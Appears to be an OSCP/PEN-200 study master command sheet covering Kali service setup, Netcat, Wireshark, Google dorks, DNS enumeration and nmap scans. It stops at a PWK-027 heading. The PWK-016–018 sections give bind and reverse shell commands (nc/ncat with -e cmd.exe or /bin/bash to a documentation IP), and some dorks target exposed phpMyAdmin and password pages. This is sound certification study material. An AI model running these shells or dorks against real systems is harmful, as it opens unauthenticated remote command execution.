---
title: "PEN-200 — Master Command Sheet"
tags:
  - pen-200
  - cheat-sheet
  - master-command-sheet
---
# PEN-200 — Master Command Sheet

[← Course Outro](148%20-%20Course%20Outro%20%E2%80%94%20Assessment%20Closure%20and%20Reporting.md) · [↑ Summary index](README.md) · [Docs home](../README.md)

Copy-ready command sections aggregated from all 149 PWK study summaries. Each clip section keeps its summary's context, exam/lab labels, commands, and explanations. Open each linked summary page for context, reasoning, and troubleshooting.

**Current references:** [OffSec OSCP+ Body of Knowledge](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge) (updated 2026-04-23) · [OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide) (updated 2026-11-30). Checked 2026-12-06. These summaries cover only part of the current BOK; check official documents before using any tool or workflow in the exam.

## How to find the right pages

- **Exact clip:** search `tag:#oscp/clip/pwk-034` (replace `034`). The tag is shared by that clip's summary, detailed lesson, and this master sheet.
- **Topic:** search a tag such as `tag:#oscp/nmap` or `tag:#oscp/sql-injection` to find related clips, lessons, and this sheet.
- **Exam area:** search `tag:#oscp/bok/information-gathering`; parent tags include nested areas. Narrow to `/passive` or `/active` when useful.
- From each summary, use its Master command sheet link to jump to that clip's section below.

Obsidian supports nested tags and the `tag:` search operator; see [Tags](https://obsidian.md/help/tags) and [Search](https://obsidian.md/help/Plugins/Search).

## Coverage and use

Groups follow current BOK domains where a reasonable match exists. Each clip's alignment is deliberately partial: a course clip is evidence for what it teaches, not proof that an objective is fully covered. Old lab utilities and retired exploitation examples remain marked supporting or lab-only in their clip sections.

Current BOK areas with little or no direct coverage in these 149 summaries include report writing, Nessus-specific scanning, modern web/API enumeration, several web attack classes, current Active Directory authentication and lateral-movement workflows, and advanced Chisel/dnscat tunnelling. Use the BOK Objective Study Guide and official BOK to plan remaining work.

## Contents

- [Course foundations and supporting skills](#course-foundations-and-supporting-skills)
- [Passive Information Gathering](#passive-information-gathering)
- [Active Information Gathering](#active-information-gathering)
- [Vulnerability Scanning](#vulnerability-scanning)
- [Fixing Exploits and Memory Corruption](#fixing-exploits-and-memory-corruption)
- [Locating Public Exploits](#locating-public-exploits)
- [Living off the Land and File Transfer](#living-off-the-land-and-file-transfer)
- [Linux Privilege Escalation](#linux-privilege-escalation)
- [Windows Privilege Escalation](#windows-privilege-escalation)
- [Client-Side Attacks](#client-side-attacks)
- [Web Application Attacks](#web-application-attacks)
- [Common Web Application Attacks](#common-web-application-attacks)
- [SQL Injection Attacks](#sql-injection-attacks)
- [Password Attacks](#password-attacks)
- [Port Redirection and SSH Tunneling](#port-redirection-and-ssh-tunneling)
- [The Metasploit Framework](#the-metasploit-framework)
- [Antivirus Evasion](#antivirus-evasion)

## Course foundations and supporting skills

**Exam alignment:** Supporting; no direct current BOK objective is assigned to this group.

<a id="pwk-000"></a>
### PWK-000 — Welcome — Course Structure and Study Approach

**Search tags:** #oscp/clip/pwk-000 #oscp/course-orientation [Summary commands](000%20-%20Welcome%20%E2%80%94%20Course%20Structure%20and%20Study%20Approach.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This orientation clip demonstrates a learning sequence, not a technical operation; there is no command to copy. Use the linked plan and crosswalk to select and track actual hands-on procedures.


<a id="pwk-001"></a>
### PWK-001 — Introduction — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-001 #oscp/introduction [Summary commands](001%20-%20Introduction%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip demonstrates menu navigation only. These supplemental checks use Nmap as a concrete example; they do not scan a target.

```bash
command -v nmap
nmap --help
man nmap
```

`command -v` reports the executable found through the current shell's search path. `--help` prints a quick option list; `man nmap` opens the installed manual. Use the topic-specific study note for a scoped command and interpretation.


<a id="pwk-002"></a>
### PWK-002 — Finding Files — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-002 #oscp/finding-files [Summary commands](002%20-%20Finding%20Files%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these examples to locate the exact course utilities on the local Kali host.

```bash
updatedb
locate sbd.exe
which sbd
find / -name 'sbd*' -exec file {} \;
```

`updatedb` may require root privileges on the installed release. `locate` searches the index, `which sbd` checks the shell's executable path, and `find` searches live files and reports each match's type. The video uses `/`; prefer `/usr/share` or another narrow starting directory when that answers the question with less output.


<a id="pwk-003"></a>
### PWK-003 — Services in Kali — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-003 #oscp/services-in-kali [Summary commands](003%20-%20Services%20in%20Kali%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Change the local Kali password (shown in the transcript)

```bash
passwd
```

Prompts interactively for the current and new password. The transcript then starts SSH without giving a terminal command; current Kali systems commonly use systemd:

```bash
sudo systemctl start ssh
systemctl status ssh
ss -lntp
sudo systemctl stop ssh
```

The status and socket checks are supplemental verification. `ss -lntp` lists listening TCP sockets and owning processes; a local listener does not establish remote reachability. These are Kali VM administration steps, not target-side exam commands.


<a id="pwk-004"></a>
### PWK-004 — SSH Service — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-004 #oscp/ssh-service [Summary commands](004%20-%20SSH%20Service%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
sudo service ssh start
sudo netstat -antp | grep sshd
sudo service ssh stop
sudo netstat -antp | grep sshd
```

The transcript uses `service ssh start/stop` and filters `netstat` output for `sshd`. `-a` lists all sockets, `-n` keeps numeric endpoints, `-t` selects TCP, and `-p` displays the process. The second check should return no SSH listener. These are Kali VM administration commands, not target-side exam commands.


<a id="pwk-005"></a>
### PWK-005 — HTTP Service — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-005 #oscp/http-service [Summary commands](005%20-%20HTTP%20Service%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip's commands are shown in the workflow. These additional checks make the HTTP response and cleanup explicit; the example is for a Kali lab VM, not an exam target.

```bash
sudo service apache2 start
curl -i http://127.0.0.1/
sudo service apache2 stop
```

`curl -i` displays response headers and body. Check for a successful HTTP status and the expected page body. Follow the workflow's backup/restore steps before changing the document root.


<a id="pwk-006"></a>
### PWK-006 — Service Management — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-006 #oscp/service-management [Summary commands](006%20-%20Service%20Management%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip directly demonstrates the legacy init-script forms. Current systemd checks below are supplemental; use the service manager available on the Kali installation.

```bash
sudo /etc/init.d/ssh start
sudo /etc/init.d/ssh stop
sudo /etc/init.d/apache2 restart
systemctl status ssh --no-pager
ss -lntp
```

The first three commands match the transcript's service actions. `systemctl status` and `ss -lntp` verify state and listening TCP sockets; neither proves remote reachability. These are local administration commands, not target exploitation steps.


<a id="pwk-007"></a>
### PWK-007 — Boot Persistence — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-007 #oscp/boot-persistence [Summary commands](007%20-%20Boot%20Persistence%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Legacy SysV init commands shown in the clip

```bash
sudo update-rc.d ssh enable
sudo update-rc.d apache2 enable
```

These request boot persistence on the course-era Kali image. They do not prove either service will start on a modern system or after reboot. Verify the active init system and resulting service state before relying on them.

### Supplemental verification on a current lab VM

```bash
systemctl is-enabled ssh apache2
systemctl status ssh apache2 --no-pager
ss -lntp
```

The first command reports boot-enable state, the second current service state, and `ss -lntp` lists listening TCP sockets. Local service state is distinct from remote reachability. This is local lab administration, not target-side exam work.


<a id="pwk-008"></a>
### PWK-008 — Bash Shell — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-008 #oscp/bash-shell [Summary commands](008%20-%20Bash%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip is conceptual; these are supplemental Bash-learning commands, not commands demonstrated in it.

```bash
bash --version
sed -n '1,160p' ./script.sh
bash -n ./script.sh
bash ./script.sh
```

`bash --version` identifies the interpreter. `sed` prints the script for review. `bash -n` checks shell syntax without executing the script. Run it only after reviewing its behavior and inputs; compare the output against the expected result.

- PWK 9 — host discovery script
- PWK 10 — ping sweep script


<a id="pwk-009"></a>
### PWK-009 — Scenario 1 — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-009 #oscp/scenario-1 [Summary commands](009%20-%20Scenario%201%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The transcript's individual `grep`, `cut`, `sort -u`, `grep -o`, `wget`, and `host` references are assembled here into a followable example. The regex is a supplemental normalized alternative; the page extraction is brittle and each candidate needs review.

### Download an in-scope page

```bash
wget -O index.html https://www.example.com/
```

### Extract and review candidate names

```bash
grep -oE '([[:alnum:]-]+\.)*example\.com' index.html | sort -u > hosts.txt
cat hosts.txt
```

### Resolve reviewed names

```bash
while IFS= read -r name; do host "$name"; done < hosts.txt
```

The loop reads one hostname per line without splitting spaces and queries DNS. Review `hosts.txt` first; only use names within the authorized scope. DNS answers can change and may contain multiple records.

For a real assessment, the current scope and exam guide take precedence over the historical Cisco.com course example. The regex pipeline is a learning aid, not a complete HTML parser or a claim that this workflow is an exam requirement.


<a id="pwk-010"></a>
### PWK-010 — Scenario 2 — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-010 #oscp/scenario-2 [Summary commands](010%20-%20Scenario%202%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Current scoped host-discovery example

```bash
mkdir -p scans
nmap -sn -n -T3 -oA scans/hosts 192.0.2.0/24
```

Replace the documentation range with an assigned, in-scope subnet. `-sn` discovers hosts without scanning ports, `-n` disables DNS lookups, `-T3` uses moderate timing, and `-oA` saves normal, grepable, and XML output. Nmap is named in the current Exam Guide; keep the scan inside the assigned scope.

### One-address ICMP check

```bash
ping -c 1 -W 1 192.0.2.10
```

`-c 1` sends one echo request and `-W 1` limits the response wait to one second on Linux iputils. A reply confirms only that ICMP response; no reply is inconclusive.

### Reproduce the course ping-sweep helper (authorized lab only)

```bash
bash ping-sweep.sh 192.0.2 10 12
```

This invokes the linked helper for `192.0.2.10` through `.12`; replace the reserved prefix with an explicitly authorized lab prefix. It uses `seq`, `ping -c 1 -W 1`, filters Linux `bytes from` output with `awk`, backgrounds each probe, and waits for them all. Results may arrive out of order; nonresponses are omitted and do not prove hosts are down. Keep the range small to avoid a burst of probes.


<a id="pwk-011"></a>
### PWK-011 — Kali Fundamentals — Essential Tools

**Search tags:** #oscp/clip/pwk-011 #oscp/kali-fundamentals [Summary commands](011%20-%20Kali%20Fundamentals%20%E2%80%94%20Essential%20Tools.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip names both tools but shows no execution. These supplemental examples illustrate the choice; consult the linked lesson notes for full procedures and current exam restrictions.

**Test an identified TCP service with Netcat:**

```bash
nc -nv -w 3 192.0.2.10 80
```

Replace the documentation IP and port with an authorized endpoint. `-n` skips name lookups, `-v` reports connection status, and `-w 3` sets a three-second timeout. A connection does not identify the application; use its protocol or service-specific enumeration next.

**Inspect an existing capture with Wireshark's CLI:**

```bash
tshark -r capture.pcapng -Y 'ip.addr == 192.0.2.10 && tcp.port == 80'
```

Replace the capture path, IP, and port. `-r` reads a saved capture and `-Y` applies a display filter. Matching packets show traffic present in that file, not all traffic on the network.

- PWK 12 — Netcat overview
- PWK 13 — Banner grabbing
- [Wireshark User's Guide](https://www.wireshark.org/docs/wsug_html/)


<a id="pwk-012"></a>
### PWK-012 — Netcat — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-012 #oscp/netcat [Summary commands](012%20-%20Netcat%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip introduces Netcat but does not show a command. These supplemental commands prepare for the directly demonstrated interaction in [PWK 13](013%20-%20Banner%20Grabbing%20—%20OSCP%20Study%20Summary.md); check local Netcat help because implementations differ.

### Client: connect to an identified service

```bash
nc -nv 192.0.2.10 25
```

Replace the documentation address with an authorized host and the port with one found during enumeration. `-n` skips lookups; `-v` reports connection status.

### Listener: controlled lab only

```bash
nc -nlvp 4444
```

Run only on the controlled receiving system; this opens local TCP/4444 and waits. Confirm the option syntax with `nc -h` on that implementation.


<a id="pwk-013"></a>
### PWK-013 — Banner Grabbing — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-013 #oscp/banner-grabbing [Summary commands](013%20-%20Banner%20Grabbing%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use these commands against ports already found on an authorized target. The transcript uses a lab mail server; its historical banners and credentials are not general values.

### SMTP greeting and harmless help request (PWK 13 lab sequence)

```bash
nc -nv 192.0.2.10 25
```

At the prompt, enter `HELP` only if the service accepts it. The response can reveal supported commands; record it as a lead.

### POP3 and IMAP greetings (PWK 13 lab sequence)

```bash
nc -nv 192.0.2.10 110
nc -nv 192.0.2.10 143
```

Replace the documentation IP with the authorized host. A prompt for credentials is not a reason to guess them. A product/version banner guides follow-up research but must be corroborated.


<a id="pwk-014"></a>
### PWK-014 — Netcat Chat — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-014 #oscp/netcat-chat [Summary commands](014%20-%20Netcat%20Chat%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Run only between controlled systems on an authorized lab network. The clip's Windows Netcat variant may use different flags; check `nc -h` on both systems before starting.

### Listener: receiver

```bash
nc -nlvp 4444
```

For a file receive, redirect output to a new destination:

```bash
nc -nlvp 4444 > incoming.bin
```

`>` creates or truncates the destination file.

### Client: Kali sender

```bash
nc -nv 192.0.2.20 4444 < ./sample.bin
```

Replace the documentation IP with the controlled listener and `sample.bin` with the file being transferred. `<` feeds the file to Netcat as standard input. Netcat provides no reliable completion status.

### Verify the received file

```bash
sha256sum ./sample.bin
```

On a Windows receiver, calculate the received-file hash with:

```bash
certutil -hashfile incoming.bin SHA256
```

Matching SHA-256 values confirm identical contents. This verification is a recommended addition; the clip instead tests whether the received `wget.exe` runs. Do not execute an untrusted binary outside an isolated lab.


<a id="pwk-015"></a>
### PWK-015 — Netcat Command Execution — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-015 #oscp/netcat #oscp/shells #oscp/post-exploitation #oscp/lab-only [Summary commands](015%20-%20Netcat%20Command%20Execution%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Detailed lesson:** PWK 15 — Executing Commands. **Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

These are post-access verification commands for an interactive shell obtained through an exam-permitted attack path. They do not create a shell.

**Linux**

```bash
whoami
hostname
id
```

`whoami` identifies the current account; `hostname` identifies the system; `id` shows UID and group memberships. Use the output to choose the correct local enumeration path.

**Windows**

```cmd
whoami
whoami /all
hostname
```

`whoami /all` displays the current identity, groups, and privileges. Record the results before assessing local escalation paths.

**Proof-file verification**

```bash
cat /root/proof.txt
```

```cmd
 type C:\Users\Administrator\Desktop\proof.txt
```

Use the actual proof-file path and the required interactive shell. The Exam Guide requires the proof contents to be retrieved with `cat` or `type` from the original location and shown with the target IP in a screenshot. Do not use a web shell for proof retrieval.

<a id="pwk-016"></a>
### PWK-016 — Bind Shell — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-016 #oscp/bind-shell [Summary commands](016%20-%20Bind%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Windows target-side listener — isolated lab only

```cmd
nc -nlvp 4444 -e cmd.exe
```

`-l` listens, `-p 4444` selects the port, `-v` prints connection status, `-n` skips name lookups, and `-e cmd.exe` attaches the command prompt. `-e` is implementation-specific and exposes remote command execution without authentication.

### Kali client — isolated lab only

```bash
nc -nv 192.0.2.10 4444
```

Replace the documentation IP with the controlled target. A connected Windows prompt confirms the lab flow. Netcat shell execution is not named by the current Exam Guide; do not assume this command is permitted in the exam.


<a id="pwk-017"></a>
### PWK-017 — Reverse Shell — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-017 #oscp/reverse-shell [Summary commands](017%20-%20Reverse%20Shell%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

### Operator listener — isolated lab only

```cmd
nc -nlvp 4444
```

The operator waits on TCP/4444. `-l` listens, `-p` selects the local port, `-v` reports connections, and `-n` skips name lookups.

### Target callback — isolated lab only

```bash
nc -nv 192.0.2.20 4444 -e /bin/bash
```

Replace the documentation IP with the controlled listener. `-e /bin/bash` attaches a shell and is implementation-specific. After connection, verify identity with `id` and host details with `uname -a`. Netcat shell execution is not named by the current Exam Guide; do not assume this command is permitted during the exam.


<a id="pwk-018"></a>
### PWK-018 — Ncat — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-018 #oscp/ncat [Summary commands](018%20-%20Ncat%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip's commands create a remote command shell and are for an isolated authorized lab only. Replace both documentation addresses; do not assume Ncat shell execution is exam-permitted.

### Windows lab listener: peer filter and TLS

```cmd
ncat -nlvp 4444 -e cmd.exe --allow 192.0.2.5 --ssl
```

Replace `192.0.2.5` with the controlled Kali address. `--allow` restricts peers, `--ssl` enables TLS, and `-e cmd.exe` attaches a shell.

### Kali lab client: TLS connection

```bash
ncat -nv 192.0.2.20 4444 --ssl
```

Replace the documentation IP with the controlled Windows listener address. `-n` skips name lookups and `-v` reports connection status. Validate the peer restriction and TLS separately.

### Verify the Windows lab shell context

```bash
ipconfig
```

This reports network configuration through the lab shell; it does not prove encryption or exam suitability.


<a id="pwk-019"></a>
### PWK-019 — Wireshark — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-019 #oscp/wireshark [Summary commands](019%20-%20Wireshark%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting; no direct current BOK objective is assigned to these Kali setup and introductory clips.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip uses Wireshark's interface and menus. These are the exact filter expressions for the lab demonstration, with the host replaced by a documentation address.

### Capture filter — set before capture

```bash
host 192.0.2.20 and tcp port 4444
```

This is capture-filter syntax. It records TCP traffic to/from the specified host on port 4444; replace the IP with the controlled lab machine.

### Display filter — apply after capture

```bash
tcp.port == 4444
```

This is display-filter syntax, not a capture filter. After applying it, select the connection and use **Follow → TCP Stream** to inspect the conversation. Cleartext may be readable; TLS application data should be encrypted, although metadata remains visible.


<a id="pwk-081"></a>
### PWK-081 — Privilege Escalation — Enumeration and Approach

**Search tags:** #oscp/clip/pwk-081 #oscp/privilege-escalation [Summary commands](081%20-%20Privilege%20Escalation%20%E2%80%94%20Enumeration%20and%20Approach.md#commands) · Detailed lesson

**BOK alignment:** Supporting simulated assessment context; no direct BOK match is inferred.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

PWK 81 is conceptual; `id` below is a supplemental first check, not a command shown in this clip.

```bash
# Record the current account and group memberships before escalation.
id
```

Use the same command after a lab attempt to verify whether effective privileges changed. Continue with the Linux privilege escalation cheat sheet for the appropriate host-specific enumeration sequence.


<a id="pwk-148"></a>
### PWK-148 — Course Outro — Assessment Closure and Reporting

**Search tags:** #oscp/clip/pwk-148 #oscp/thank-you [Summary commands](148%20-%20Course%20Outro%20%E2%80%94%20Assessment%20Closure%20and%20Reporting.md#commands) · Detailed lesson

**BOK alignment:** Course outro; no technical objective or command is demonstrated.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This outro contains no technical procedure, command, input, or test result. There is nothing to reproduce; continue with authorized lab practice and current official exam/reporting documentation. See the PWK-148 transcript and lesson note.


## Passive Information Gathering

**Exam area:** `#oscp/bok/information-gathering/passive`. Partial support for OSINT and passive web/DNS information gathering.

<a id="pwk-020"></a>
### PWK-020 — Passive Information Gathering — Public Research

**Search tags:** #oscp/clip/pwk-020 #oscp/bok/information-gathering/passive #oscp/passive-information-gathering [Summary commands](020%20-%20Passive%20Information%20Gathering%20%E2%80%94%20Public%20Research.md#commands) · Detailed lesson

**BOK alignment:** Partial support for OSINT and passive web/DNS information gathering.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip describes a research phase, not a terminal procedure. These are illustrative search-engine queries; replace `example.com` with an in-scope organization domain and verify results at the original source.

```text
site:example.com
site:example.com (about OR contact OR careers)
site:example.com inurl:login
```

Use each query to answer one question. A result is a lead, not proof that the referenced host belongs to the authorized target or is in scope.


<a id="pwk-021"></a>
### PWK-021 — Google Search — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-021 #oscp/bok/information-gathering/passive #oscp/google-search [Summary commands](021%20-%20Google%20Search%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for OSINT and passive web/DNS information gathering.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

These are search-engine queries, not shell commands. They adapt the operators demonstrated in the clip to a documentation domain; use only an authorized domain and validate each result.

```text
site:example.com
site:example.com -site:www.example.com
site:example.com filetype:pptx "penetration testing"
```

The first query finds indexed domain results, the second suppresses the primary `www` host, and the third looks for matching PowerPoint files. Search results can be stale and are not a complete asset list.


<a id="pwk-022"></a>
### PWK-022 — Google Hacking — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-022 #oscp/bok/information-gathering/passive #oscp/google-hacking [Summary commands](022%20-%20Google%20Hacking%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for OSINT and passive web/DNS information gathering.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

These are search-engine queries, not shell commands. They adapt the clip's `intitle:` and `inurl:` examples to a domain filter; replace `example.com` only with an authorized domain.

```text
site:example.com intitle:"VNC Viewer for Java"
site:example.com inurl:control/userimage.html
site:example.com intitle:phpMyAdmin
```

Use a result only as a lead. Verify the original URL and follow the written scope; do not attempt default credentials or access/change exposed data based only on a search hit.


<a id="pwk-023"></a>
### PWK-023 — GHDB — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-023 #oscp/bok/information-gathering/passive #oscp/ghdb [Summary commands](023%20-%20GHDB%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for OSINT and passive web/DNS information gathering.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Search-engine queries are not shell commands. These are illustrative, domain-scoped queries; only the categories are shown in the clip.

```text
site:example.com filetype:pdf
site:example.com ("password" OR "username")
site:example.com intitle:index.of
```

Replace `example.com` with an authorized domain. Use one focused query at a time; verify each result at its original URL and avoid collecting unrelated personal or sensitive data. GHDB contains many patterns—adapt only the one relevant to an observed lead.


## Active Information Gathering

**Exam area:** `#oscp/bok/information-gathering/active`. Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

<a id="pwk-024"></a>
### PWK-024 — Active information gathering — scope and progression

**Search tags:** #oscp/clip/pwk-024 #oscp/bok/information-gathering/active #oscp/overview [Summary commands](024%20-%20Active%20information%20gathering%20%E2%80%94%20scope%20and%20progression.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

For an assigned subnet, host discovery is the first direct probe. This supplemental example shows the scope check and evidence capture; follow [[34 - Nmap|PWK 34]] for port and service enumeration.

```bash
mkdir -p scans
nmap -sn -n -T3 -oA scans/hosts 192.0.2.0/24
```

Replace the documentation range with an authorized range. `-sn` checks host availability without port scanning, `-n` disables DNS lookups, `-T3` uses moderate timing, and `-oA` saves multiple output formats.


<a id="pwk-025"></a>
### PWK-025 — DNS Enumeration — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-025 #oscp/bok/information-gathering/active #oscp/dns-enumeration [Summary commands](025%20-%20DNS%20Enumeration%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The course demonstrates these four queries on `megacorpone.com`; use the documentation domain below as a copyable pattern and substitute only authorized assessment data.

### Name servers

```bash
host -t ns example.com
```

### Mail exchangers

```bash
host -t mx example.com
```

### Candidate address lookup

```bash
host www.example.com
```

`has address` shows a DNS address response. It does not show an open service.

### Negative candidate example

```bash
host nonexistent-hostname.example.com
```

This tests only that name. A negative answer does not establish that no other names exist.


<a id="pwk-026"></a>
### PWK-026 — Forward DNS Lookup — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-026 #oscp/bok/information-gathering/active #oscp/forward-dns-lookup [Summary commands](026%20-%20Forward%20DNS%20Lookup%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source uses `list.txt`, `host`, `grep`, and `cut`; the script below keeps the same small-list workflow while quoting inputs and accepting the domain as an argument. It is a normalized learning example, not a verbatim copy.

### Candidate labels

```bash
printf '%s\n' www ftp mail owa proxy router admin > hosts.txt
```

### `forward.sh`

```bash
#!/usr/bin/env bash
set -u
domain=${1:?Usage: bash forward.sh domain [names-file]}
names_file=${2:-hosts.txt}
while IFS= read -r label; do
  [[ -z "$label" ]] && continue
  host "${label}.${domain}" | awk '/ has address / { print $1, $4 }'
done < "$names_file"
```

`while IFS= read -r` reads each line without splitting; `awk` prints the queried FQDN and returned IPv4 address. This depends on the `host` output format, as in the source.

### Run the lookup

```bash
bash forward.sh example.com hosts.txt
```

Replace the domain with an authorized domain. `bash forward.sh` runs the script without needing executable permissions; the source instead uses `chmod 755 forward.sh` followed by `./forward.sh`.


<a id="pwk-027"></a>
### PWK-027 — Reverse DNS Lookup — OSCP Study Summary

